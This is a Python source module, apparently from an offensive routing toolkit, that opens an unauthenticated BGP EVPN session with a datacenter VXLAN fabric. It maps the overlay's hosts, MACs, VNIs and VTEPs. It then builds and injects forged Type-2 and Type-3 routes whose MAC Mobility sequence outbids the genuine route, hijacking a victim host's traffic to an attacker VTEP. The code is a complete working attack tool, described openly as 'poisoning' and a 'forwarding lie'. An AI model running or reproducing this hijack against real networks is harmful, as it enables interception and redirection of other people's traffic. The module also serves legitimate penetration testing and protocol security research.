"""EVPN control-plane reconnaissance.

VXLAN's modern control plane is **BGP EVPN** (RFC 7432): instead of learning
``{MAC -> remote VTEP}`` from the data plane (flood-and-learn), the VTEPs
advertise MAC/IP reachability as MP-BGP **EVPN NLRI** (AFI 25 L2VPN / SAFI 70
EVPN). A route-reflector reflects those routes so every VTEP installs the same
overlay forwarding state.

That control plane is also an attack surface. If you can peer the fabric's BGP
EVPN -- at a route-reflector, or a leaf that accepts the session (the same
unauthenticated-adjacency premise the rest of Routopsy relies on) -- you first
*listen*: the fabric hands you the entire overlay map. Every **Type-2 (MAC/IP
Advertisement)** route tells you a host MAC, its IP, the VNI it lives on, and
which VTEP it sits behind; every **Type-3 (Inclusive Multicast Ethernet Tag)**
route enumerates the VTEPs themselves. That is this module: a self-contained,
receive-only BGP EVPN peer that opens a session, advertises nothing, and reports
the overlay it learns. It is the recon that a later Type-2 MAC hijack builds on.

BGP is TCP-based, so this speaks the protocol over a raw TCP socket with
``struct`` rather than the UDP/L2 packet-craft the other overlay modules use.
scapy 2.x has no EVPN NLRI parser, so the NLRI is decoded here by hand; the
encoding was confirmed against FRRouting 10.7.
"""

import socket
import struct
import time as _time

# --- BGP constants -----------------------------------------------------------

BGP_PORT = 179
BGP_VERSION = 4
BGP_MARKER = b"\xff" * 16

# Message types
BGP_OPEN = 1
BGP_UPDATE = 2
BGP_NOTIFICATION = 3
BGP_KEEPALIVE = 4

# Address family for EVPN
AFI_L2VPN = 25
SAFI_EVPN = 70

# Optional-parameter / capability codes used in OPEN
BGP_OPTPARAM_CAPABILITY = 2
BGP_CAP_MULTIPROTOCOL = 1
BGP_CAP_FOUR_BYTE_ASN = 65

# Path-attribute type codes we care about
BGP_ATTR_MP_REACH_NLRI = 14
BGP_ATTR_MP_UNREACH_NLRI = 15

# EVPN route types (RFC 7432 / RFC 9136)
EVPN_RT_ETH_AD = 1          # Ethernet Auto-Discovery
EVPN_RT_MAC_IP = 2          # MAC/IP Advertisement
EVPN_RT_IMET = 3            # Inclusive Multicast Ethernet Tag
EVPN_RT_ETH_SEG = 4         # Ethernet Segment
EVPN_RT_IP_PREFIX = 5       # IP Prefix (RFC 9136)

# Well-known path attributes used when *originating* a route
BGP_ATTR_ORIGIN = 1
BGP_ATTR_AS_PATH = 2
BGP_ATTR_LOCAL_PREF = 5
BGP_ATTR_EXT_COMMUNITIES = 16

BGP_ORIGIN_IGP = 0

# Extended-community high-order type bytes
EC_TYPE_TWO_OCTET_AS = 0x00     # 2-octet AS specific
EC_SUB_ROUTE_TARGET = 0x02      # Route Target
EC_TYPE_OPAQUE = 0x03           # Opaque
EC_SUB_ENCAP = 0x0C             # Encapsulation (tunnel type)
EC_TYPE_EVPN = 0x06             # EVPN
EC_SUB_MAC_MOBILITY = 0x00      # MAC Mobility
TUNNEL_TYPE_VXLAN = 8           # RFC 8365 / IANA tunnel type

DEFAULT_HOLD_TIME = 90


# --- message framing ---------------------------------------------------------

def _frame(msg_type, body=b""):
    """Wrap a BGP message body in the 19-byte header (marker/length/type)."""
    total = 19 + len(body)
    return BGP_MARKER + struct.pack("!HB", total, msg_type) + body


def build_open(my_as, router_id, hold_time=DEFAULT_HOLD_TIME):
    """Build a BGP OPEN announcing the MP-BGP L2VPN/EVPN + 4-byte-ASN caps.

    ``my_as`` is the AS we present; for an iBGP fabric it must match the fabric
    AS. ``router_id`` is a dotted-quad string. The AS field in the fixed header
    is clamped to AS_TRANS (23456) when ``my_as`` exceeds 16 bits, with the real
    value carried in the 4-byte-ASN capability.
    """
    # Capability: Multiprotocol (AFI=25 L2VPN, reserved, SAFI=70 EVPN)
    mp = struct.pack("!HBB", AFI_L2VPN, 0, SAFI_EVPN)
    cap_mp = struct.pack("!BB", BGP_CAP_MULTIPROTOCOL, len(mp)) + mp
    # Capability: 4-octet ASN
    four = struct.pack("!I", my_as)
    cap_as = struct.pack("!BB", BGP_CAP_FOUR_BYTE_ASN, len(four)) + four
    caps = cap_mp + cap_as
    optparm = struct.pack("!BB", BGP_OPTPARAM_CAPABILITY, len(caps)) + caps

    header_as = my_as if my_as < 0x10000 else 23456  # AS_TRANS
    body = struct.pack("!BHH", BGP_VERSION, header_as, hold_time)
    body += socket.inet_aton(router_id)
    body += struct.pack("!B", len(optparm)) + optparm
    return _frame(BGP_OPEN, body)


def build_keepalive():
    return _frame(BGP_KEEPALIVE)


def parse_open_hold(body):
    """Return the hold time (seconds) a peer advertised in its OPEN body.

    OPEN body is version(1) my_as(2) holdtime(2) bgp_id(4) .... Returns ``None``
    if the body is too short. A negotiated hold of 0 disables the timer.
    """
    if len(body) < 5:
        return None
    return struct.unpack("!H", body[3:5])[0]


def iter_messages(buf):
    """Split a byte buffer into complete BGP messages.

    Yields ``(msg_type, body)`` for each complete message and returns the
    unconsumed remainder via the final ``StopIteration`` value -- callers should
    use :func:`split_messages` which returns both as a tuple.
    """
    raise NotImplementedError  # pragma: no cover - use split_messages


def split_messages(buf):
    """Return ``(messages, remainder)`` where messages is a list of
    ``(msg_type, body)`` and remainder is the trailing partial bytes."""
    out = []
    while len(buf) >= 19:
        total, msg_type = struct.unpack("!HB", buf[16:19])
        if total < 19 or len(buf) < total:
            break
        body = buf[19:total]
        out.append((msg_type, body))
        buf = buf[total:]
    return out, buf


# --- EVPN NLRI decoding ------------------------------------------------------

def decode_rd(raw):
    """Render an 8-byte Route Distinguisher as a readable string.

    Type 0: ``<2-byte-asn>:<4-byte-num>``. Type 1: ``<ipv4>:<2-byte-num>``.
    Type 2: ``<4-byte-asn>:<2-byte-num>``. Unknown types fall back to hex.
    """
    if len(raw) != 8:
        return raw.hex()
    rd_type = struct.unpack("!H", raw[0:2])[0]
    if rd_type == 0:
        admin, assigned = struct.unpack("!HI", raw[2:8])
        return "{}:{}".format(admin, assigned)
    if rd_type == 1:
        admin = socket.inet_ntoa(raw[2:6])
        assigned = struct.unpack("!H", raw[6:8])[0]
        return "{}:{}".format(admin, assigned)
    if rd_type == 2:
        admin, assigned = struct.unpack("!IH", raw[2:8])
        return "{}:{}".format(admin, assigned)
    return raw.hex()


def _decode_label(raw3):
    """Decode a 3-byte MPLS label field into the VXLAN VNI.

    FRR encodes the VNI directly in the 24-bit field for VXLAN EVPN (confirmed:
    VNI 10100 -> ``00 27 74``). Some stacks instead carry it in the high-order
    20 bits (label semantics); we return the direct value, which matches FRR and
    Linux VXLAN, and ignore the low nibble if it is zero padding.
    """
    if len(raw3) != 3:
        return None
    val = int.from_bytes(raw3, "big")
    # If the low nibble is zero and the shifted value is a plausible VNI, the
    # sender used label-shifted encoding; prefer the direct value otherwise.
    if val & 0x0F == 0 and (val >> 4) and (val & 0xFFFFF0) == val:
        shifted = val >> 4
        # Heuristic: direct value wins unless it is implausibly large (>16M is
        # impossible for 24-bit anyway); keep direct, expose shifted for callers.
        return val if val <= 0xFFFFFF else shifted
    return val


def _decode_ip(raw):
    if len(raw) == 4:
        return socket.inet_ntoa(raw)
    if len(raw) == 16:
        return socket.inet_ntop(socket.AF_INET6, raw)
    return raw.hex() if raw else ""


def parse_evpn_nlri(nlri):
    """Decode a run of EVPN NLRI entries into a list of route dicts.

    Each entry is ``route_type``/``length``/value. Types 2 (MAC/IP), 3 (IMET)
    and 5 (IP-prefix) are decoded in detail; others are returned with their raw
    value so nothing is silently dropped.
    """
    routes = []
    i = 0
    n = len(nlri)
    while i + 2 <= n:
        rtype = nlri[i]
        rlen = nlri[i + 1]
        val = nlri[i + 2:i + 2 + rlen]
        i += 2 + rlen
        if len(val) < rlen:
            break  # truncated
        entry = {"route_type": rtype, "raw": val.hex()}
        if rtype == EVPN_RT_MAC_IP and len(val) >= 25:
            entry["rd"] = decode_rd(val[0:8])
            entry["esi"] = val[8:18].hex()
            entry["eth_tag"] = struct.unpack("!I", val[18:22])[0]
            mac_len = val[22]
            mac = val[23:29]
            entry["mac"] = ":".join("%02x" % b for b in mac)
            ip_len = val[29]
            p = 30
            ip_bytes = ip_len // 8
            ip = val[p:p + ip_bytes]
            p += ip_bytes
            entry["ip"] = _decode_ip(ip)
            label = val[p:p + 3]
            entry["vni"] = _decode_label(label)
        elif rtype == EVPN_RT_IMET and len(val) >= 13:
            entry["rd"] = decode_rd(val[0:8])
            entry["eth_tag"] = struct.unpack("!I", val[8:12])[0]
            ip_len = val[12]
            entry["orig_ip"] = _decode_ip(val[13:13 + ip_len // 8])
        elif rtype == EVPN_RT_IP_PREFIX and len(val) >= 8:
            entry["rd"] = decode_rd(val[0:8])
            # ESI(10) ethtag(4) prefixlen(1) prefix(4/16) gw(4/16) label(3)
            try:
                entry["eth_tag"] = struct.unpack("!I", val[18:22])[0]
                plen = val[22]
                rest = val[23:]
                addr_len = 16 if (len(rest) - 3) // 2 == 16 else 4
                entry["prefix"] = "{}/{}".format(_decode_ip(rest[0:addr_len]), plen)
                entry["gateway"] = _decode_ip(rest[addr_len:addr_len * 2])
                entry["vni"] = _decode_label(rest[addr_len * 2:addr_len * 2 + 3])
            except (struct.error, IndexError):
                pass
        routes.append(entry)
    return routes


def parse_mp_reach(attr_value):
    """Decode an MP_REACH_NLRI attribute value for EVPN.

    Returns ``(afi, safi, next_hop, routes)``. ``next_hop`` is the advertising
    VTEP's IP -- the key field: it is where traffic for the advertised MACs is
    tunnelled.
    """
    if len(attr_value) < 4:
        return None, None, "", []
    afi, safi = struct.unpack("!HB", attr_value[0:3])
    nh_len = attr_value[3]
    nh = attr_value[4:4 + nh_len]
    p = 4 + nh_len
    p += 1  # reserved SNPA count byte
    routes = parse_evpn_nlri(attr_value[p:])
    return afi, safi, _decode_ip(nh), routes


def parse_mp_unreach(attr_value):
    """Decode an MP_UNREACH_NLRI (withdraw) attribute value for EVPN."""
    if len(attr_value) < 3:
        return None, None, []
    afi, safi = struct.unpack("!HB", attr_value[0:3])
    return afi, safi, parse_evpn_nlri(attr_value[3:])


def parse_update(body):
    """Parse a BGP UPDATE body, returning advertised EVPN routes.

    Returns a list of ``(kind, next_hop, routes)`` where kind is 'reach' or
    'withdraw'. Only MP_REACH/MP_UNREACH EVPN attributes are returned.
    """
    results = []
    if len(body) < 2:
        return results
    wd_len = struct.unpack("!H", body[0:2])[0]
    p = 2 + wd_len
    if p + 2 > len(body):
        return results
    tpa_len = struct.unpack("!H", body[p:p + 2])[0]
    p += 2
    attrs = body[p:p + tpa_len]
    i = 0
    while i + 2 <= len(attrs):
        flags = attrs[i]
        tcode = attrs[i + 1]
        i += 2
        if flags & 0x10:  # extended length
            if i + 2 > len(attrs):
                break
            alen = struct.unpack("!H", attrs[i:i + 2])[0]
            i += 2
        else:
            alen = attrs[i]
            i += 1
        aval = attrs[i:i + alen]
        i += alen
        if tcode == BGP_ATTR_MP_REACH_NLRI:
            afi, safi, nh, routes = parse_mp_reach(aval)
            if afi == AFI_L2VPN and safi == SAFI_EVPN:
                results.append(("reach", nh, routes))
        elif tcode == BGP_ATTR_MP_UNREACH_NLRI:
            afi, safi, routes = parse_mp_unreach(aval)
            if afi == AFI_L2VPN and safi == SAFI_EVPN:
                results.append(("withdraw", "", routes))
    return results


# --- overlay map aggregation -------------------------------------------------

def summarize(reach_events):
    """Aggregate ('reach', next_hop, routes) events into an overlay map.

    Returns a dict with:
      vnis   -> sorted list of VNIs seen
      vteps  -> sorted list of VTEP IPs (from Type-3 + Type-2 next-hops)
      macs   -> list of {mac, ip, vni, vtep, rd} from Type-2 (deduped)
      imet   -> list of {vtep, rd} from Type-3
    """
    vnis = set()
    vteps = set()
    macs = {}
    imet = []
    for kind, next_hop, routes in reach_events:
        if kind != "reach":
            continue
        for r in routes:
            rt = r.get("route_type")
            if rt == EVPN_RT_MAC_IP:
                if r.get("vni"):
                    vnis.add(r["vni"])
                if next_hop:
                    vteps.add(next_hop)
                key = (r.get("mac"), r.get("ip"), r.get("vni"), next_hop)
                if r.get("mac") and r["mac"] != "00:00:00:00:00:00":
                    macs[key] = {
                        "mac": r.get("mac"),
                        "ip": r.get("ip", ""),
                        "vni": r.get("vni"),
                        "vtep": next_hop,
                        "rd": r.get("rd", ""),
                    }
            elif rt == EVPN_RT_IMET:
                orig = r.get("orig_ip", next_hop)
                if orig:
                    vteps.add(orig)
                imet.append({"vtep": orig, "rd": r.get("rd", "")})
    return {
        "vnis": sorted(v for v in vnis if v is not None),
        "vteps": sorted(vteps),
        "macs": list(macs.values()),
        "imet": imet,
    }


# --- EVPN NLRI encoding (the inject side: mirror of the decoder) -------------

def encode_rd(rd):
    """Encode a Route Distinguisher string back into 8 bytes.

    Accepts the forms :func:`decode_rd` produces: ``<ipv4>:<num>`` -> type 1,
    ``<asn>:<num>`` -> type 0 (2-byte AS) or type 2 (4-byte AS). A 16-hex-char
    string is taken as raw bytes. Round-trips every RD the recon side decodes.
    """
    if isinstance(rd, (bytes, bytearray)):
        return bytes(rd)
    if ":" not in rd:
        # bare hex fallback (what decode_rd emits for unknown types)
        return bytes.fromhex(rd)[:8].ljust(8, b"\x00")
    admin, assigned = rd.rsplit(":", 1)
    assigned = int(assigned)
    if _looks_like_ipv4(admin):
        return struct.pack("!H", 1) + socket.inet_aton(admin) + struct.pack(
            "!H", assigned)
    asn = int(admin)
    if asn <= 0xFFFF:
        return struct.pack("!HHI", 0, asn, assigned)
    return struct.pack("!HIH", 2, asn, assigned)


def _looks_like_ipv4(s):
    parts = s.split(".")
    if len(parts) != 4:
        return False
    try:
        return all(0 <= int(p) <= 255 for p in parts)
    except ValueError:
        return False


def encode_label(vni):
    """Encode a VXLAN VNI into the 3-byte MPLS-label field (VNI direct)."""
    return int(vni).to_bytes(3, "big")


def encode_mac(mac):
    """Encode ``aa:bb:cc:dd:ee:ff`` into 6 bytes."""
    return bytes(int(b, 16) for b in mac.split(":"))


def _encode_ip(ip):
    """Return ``(ip_bit_length, address_bytes)`` for an IPv4/IPv6 string.

    Empty/None yields ``(0, b"")`` -- a MAC-only Type-2 route.
    """
    if not ip:
        return 0, b""
    if ":" in ip:
        return 128, socket.inet_pton(socket.AF_INET6, ip)
    return 32, socket.inet_aton(ip)


def build_mac_ip_nlri(rd, mac, vni, ip=None, esi=b"\x00" * 10, eth_tag=0):
    """Build a Type-2 (MAC/IP Advertisement) NLRI entry.

    This is the forwarding lie: advertised with a next-hop of the attacker's
    VTEP, every leaf installs ``mac -> attacker`` for ``vni``. ``ip`` None/empty
    produces a MAC-only route (``mac_len=48``, ``ip_len=0``). Exact mirror of the
    Type-2 branch in :func:`parse_evpn_nlri`.
    """
    ip_len, ip_bytes = _encode_ip(ip)
    val = encode_rd(rd)
    val += bytes(esi)[:10].ljust(10, b"\x00")
    val += struct.pack("!I", eth_tag)
    val += struct.pack("!B", 48) + encode_mac(mac)
    val += struct.pack("!B", ip_len) + ip_bytes
    val += encode_label(vni)
    return struct.pack("!BB", EVPN_RT_MAC_IP, len(val)) + val


def build_imet_nlri(rd, orig_ip, eth_tag=0):
    """Build a Type-3 (Inclusive Multicast Ethernet Tag) NLRI entry.

    Registers the attacker as a VTEP for the VNI so leaves add it to the flood
    list. Mirror of the Type-3 branch in :func:`parse_evpn_nlri`.
    """
    ip_len, ip_bytes = _encode_ip(orig_ip)
    val = encode_rd(rd) + struct.pack("!I", eth_tag)
    val += struct.pack("!B", ip_len) + ip_bytes
    return struct.pack("!BB", EVPN_RT_IMET, len(val)) + val


# --- extended communities ----------------------------------------------------

def ext_comm_route_target(asn, vni):
    """Build the auto-derived EVPN Route Target ``AS:VNI`` (8 bytes).

    FRR imports a Type-2/Type-3 into a VNI's MAC-VRF only when the route carries
    the matching import RT; with ``advertise-all-vni`` and no explicit RT, that
    RT is auto-derived as ``AS:VNI``. 2-octet AS form is used (the lab AS fits).
    """
    return struct.pack("!BBHI", EC_TYPE_TWO_OCTET_AS, EC_SUB_ROUTE_TARGET,
                       asn & 0xFFFF, int(vni))


def ext_comm_encap_vxlan():
    """Build the Encapsulation extended community advertising VXLAN."""
    return struct.pack("!BB", EC_TYPE_OPAQUE, EC_SUB_ENCAP) + b"\x00\x00\x00\x00" \
        + struct.pack("!H", TUNNEL_TYPE_VXLAN)


def ext_comm_mac_mobility(seq, sticky=False):
    """Build the MAC Mobility extended community.

    When a MAC is already advertised by the real VTEP, the receiver prefers the
    advertisement with the **higher sequence number** (RFC 7432 S15), so a hijack
    must out-sequence the genuine route (which is seq 0 for a stable host). The
    sticky/static bit additionally pins the MAC so the victim's own re-learn does
    not immediately reclaim it.
    """
    flags = 0x01 if sticky else 0x00
    return struct.pack("!BBBBI", EC_TYPE_EVPN, EC_SUB_MAC_MOBILITY, flags, 0,
                       int(seq))


# --- UPDATE building ---------------------------------------------------------

def _path_attr(flags, tcode, value):
    """Encode one path attribute, choosing 1- or 2-byte length as needed."""
    if len(value) > 0xFF or (flags & 0x10):
        flags |= 0x10
        return struct.pack("!BBH", flags, tcode, len(value)) + value
    return struct.pack("!BBB", flags, tcode, len(value)) + value


def build_mp_reach(next_hop, nlri_entries, afi=AFI_L2VPN, safi=SAFI_EVPN):
    """Build an MP_REACH_NLRI attribute value. Mirror of :func:`parse_mp_reach`.

    ``next_hop`` is the attacker VTEP IP -- the address every receiving leaf will
    tunnel the hijacked MAC's traffic to.
    """
    nh = socket.inet_aton(next_hop) if _looks_like_ipv4(next_hop) else \
        socket.inet_pton(socket.AF_INET6, next_hop)
    val = struct.pack("!HB", afi, safi)
    val += struct.pack("!B", len(nh)) + nh
    val += b"\x00"  # reserved SNPA count
    val += b"".join(nlri_entries)
    return val


def build_update(next_hop, nlri_entries, ext_comms=(), local_pref=100,
                 origin=BGP_ORIGIN_IGP):
    """Assemble a full BGP UPDATE advertising EVPN ``nlri_entries``.

    Carries the minimum iBGP well-known attributes FRR expects (ORIGIN, empty
    AS_PATH, LOCAL_PREF) plus the Extended Communities (Route Target / Encap /
    MAC Mobility) and the MP_REACH_NLRI. No IPv4-unicast NLRI, so withdrawn-len
    and the trailing NLRI field are both empty.
    """
    attrs = b""
    # ORIGIN (well-known, transitive)
    attrs += _path_attr(0x40, BGP_ATTR_ORIGIN, struct.pack("!B", origin))
    # AS_PATH (well-known, transitive) -- empty for iBGP
    attrs += _path_attr(0x40, BGP_ATTR_AS_PATH, b"")
    # LOCAL_PREF (well-known, transitive)
    attrs += _path_attr(0x40, BGP_ATTR_LOCAL_PREF, struct.pack("!I", local_pref))
    # Extended Communities (optional, transitive)
    if ext_comms:
        attrs += _path_attr(0xC0, BGP_ATTR_EXT_COMMUNITIES, b"".join(ext_comms))
    # MP_REACH_NLRI (optional, non-transitive)
    attrs += _path_attr(0x80, BGP_ATTR_MP_REACH_NLRI,
                        build_mp_reach(next_hop, nlri_entries))
    body = struct.pack("!H", 0) + struct.pack("!H", len(attrs)) + attrs
    return _frame(BGP_UPDATE, body)


# --- the recon session -------------------------------------------------------

def _open_socket(peer, port, local_ip, timeout):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    if local_ip:
        s.bind((local_ip, 0))
    s.settimeout(timeout)
    s.connect((peer, port))
    return s


def scan(peer, local_as, local_ip, router_id=None, listen=20, port=BGP_PORT,
         hold_time=DEFAULT_HOLD_TIME, connect=None, progress=None):
    """Peer BGP EVPN with ``peer`` (receive-only) and collect the overlay map.

    Opens a session presenting AS ``local_as`` (match the fabric AS for iBGP),
    advertises nothing, listens ``listen`` seconds for UPDATEs, and returns the
    :func:`summarize` overlay map plus the raw reach events. ``connect`` is an
    injectable factory ``(peer, port, local_ip, timeout) -> socket-like`` for
    tests; it defaults to a real TCP socket.
    """
    router_id = router_id or local_ip or "0.0.0.1"
    connect = connect or _open_socket
    s = connect(peer, port, local_ip, max(2.0, min(listen, 5.0)))

    reach_events = []
    established = False
    try:
        s.sendall(build_open(local_as, router_id, hold_time))
        s.sendall(build_keepalive())
        buf = b""
        deadline = _time.time() + listen
        while _time.time() < deadline:
            try:
                data = s.recv(8192)
            except socket.timeout:
                try:
                    s.sendall(build_keepalive())
                except OSError:
                    break
                continue
            if not data:
                break
            buf += data
            messages, buf = split_messages(buf)
            for msg_type, body in messages:
                if msg_type == BGP_OPEN:
                    s.sendall(build_keepalive())
                elif msg_type == BGP_KEEPALIVE:
                    if not established:
                        established = True
                        if progress:
                            progress("established", None)
                elif msg_type == BGP_UPDATE:
                    for kind, nh, routes in parse_update(body):
                        reach_events.append((kind, nh, routes))
                        if progress and kind == "reach":
                            for r in routes:
                                progress("route", r)
                elif msg_type == BGP_NOTIFICATION:
                    break
    finally:
        try:
            s.close()
        except OSError:
            pass

    return {
        "established": established,
        "events": reach_events,
        "overlay": summarize(reach_events),
    }


# --- the Type-2 MAC hijack ---------------------------------------------------

def build_hijack_updates(victim_mac, attacker_vtep, vni, local_as, rd,
                         victim_ip=None, mobility_seq=1, sticky=False,
                         announce_vtep=True):
    """Build the UPDATE(s) that poison ``victim_mac`` towards the attacker.

    Returns a list of framed BGP UPDATE messages: optionally a Type-3 IMET that
    registers the attacker as a VTEP for ``vni``, then the Type-2 MAC/IP route
    that claims ``victim_mac`` lives behind ``attacker_vtep``. All carry the
    auto-derived Route Target for ``vni`` (so remote leaves import them) and the
    VXLAN encapsulation community; the Type-2 also carries a MAC Mobility
    community so it out-sequences the genuine advertisement.
    """
    rt = ext_comm_route_target(local_as, vni)
    encap = ext_comm_encap_vxlan()
    updates = []
    if announce_vtep:
        imet = build_imet_nlri(rd, attacker_vtep)
        updates.append(build_update(attacker_vtep, [imet], ext_comms=(rt, encap)))
    mac_nlri = build_mac_ip_nlri(rd, victim_mac, vni, ip=victim_ip)
    mobility = ext_comm_mac_mobility(mobility_seq, sticky=sticky)
    updates.append(build_update(attacker_vtep, [mac_nlri],
                                ext_comms=(rt, encap, mobility)))
    return updates


def hijack(peer, local_as, local_ip, victim_mac, attacker_vtep, vni,
           rd=None, victim_ip=None, router_id=None, mobility_seq=1,
           sticky=False, announce_vtep=True, hold_time=DEFAULT_HOLD_TIME,
           duration=60, port=BGP_PORT, connect=None, progress=None):
    """Peer BGP EVPN and advertise a Type-2 route hijacking ``victim_mac``.

    Opens a session as AS ``local_as`` (match the fabric AS for iBGP), waits for
    it to come up, injects the poisoning UPDATE(s), then holds the session open
    for ``duration`` seconds sending keepalives so the route stays installed --
    withdrawing it the moment the session drops. While holding, it keeps reading
    and reports any EVPN routes it observes (e.g. the real VTEP re-asserting the
    MAC). ``connect`` is an injectable socket factory for tests.
    """
    router_id = router_id or local_ip or attacker_vtep or "0.0.0.1"
    rd = rd or "{}:2".format(router_id)
    connect = connect or _open_socket
    s = connect(peer, port, local_ip, max(2.0, min(duration, 5.0)))

    updates = build_hijack_updates(
        victim_mac, attacker_vtep, vni, local_as, rd, victim_ip=victim_ip,
        mobility_seq=mobility_seq, sticky=sticky, announce_vtep=announce_vtep)

    established = False
    advertised = False
    observed = []

    def _ka_interval(hold):
        # Keepalive cadence must track the *negotiated* hold, not ours: an FRR
        # datacenter-profile fabric negotiates a 9s hold and tears the session
        # down (NOTIFICATION 4/0, hold-timer-expired) if we keepalive on our own
        # slow 90s hold. hold 0 disables the timer -> a lazy 30s poke.
        return 30.0 if not hold else max(1.0, hold / 3.0)

    try:
        s.sendall(build_open(local_as, router_id, hold_time))
        s.sendall(build_keepalive())
        # Wake often enough to honour even an aggressive negotiated hold.
        try:
            s.settimeout(2.0)
        except OSError:
            pass
        buf = b""
        ka_interval = _ka_interval(hold_time)
        deadline = _time.time() + duration
        next_ka = _time.time() + ka_interval
        while _time.time() < deadline:
            now = _time.time()
            if now >= next_ka:
                try:
                    s.sendall(build_keepalive())
                except OSError:
                    break
                next_ka = now + ka_interval
            try:
                data = s.recv(8192)
            except socket.timeout:
                continue
            if not data:
                break
            buf += data
            messages, buf = split_messages(buf)
            for msg_type, body in messages:
                if msg_type == BGP_OPEN:
                    # Re-cadence to the negotiated hold = min(ours, peer's).
                    peer_hold = parse_open_hold(body)
                    if peer_hold is not None:
                        negotiated = min(hold_time, peer_hold) if peer_hold \
                            else hold_time
                        ka_interval = _ka_interval(negotiated)
                        next_ka = _time.time() + ka_interval
                    s.sendall(build_keepalive())
                elif msg_type == BGP_KEEPALIVE:
                    if not established:
                        established = True
                        if progress:
                            progress("established", None)
                    if established and not advertised:
                        for upd in updates:
                            s.sendall(upd)
                        advertised = True
                        if progress:
                            progress("advertised", len(updates))
                elif msg_type == BGP_UPDATE:
                    for kind, nh, routes in parse_update(body):
                        observed.append((kind, nh, routes))
                        if progress:
                            for r in routes:
                                progress("observed", (kind, nh, r))
                elif msg_type == BGP_NOTIFICATION:
                    if progress:
                        progress("notification", body.hex())
                    break
    finally:
        try:
            s.close()
        except OSError:
            pass

    return {
        "established": established,
        "advertised": advertised,
        "updates_sent": len(updates) if advertised else 0,
        "victim_mac": victim_mac,
        "attacker_vtep": attacker_vtep,
        "vni": vni,
        "observed": observed,
    }
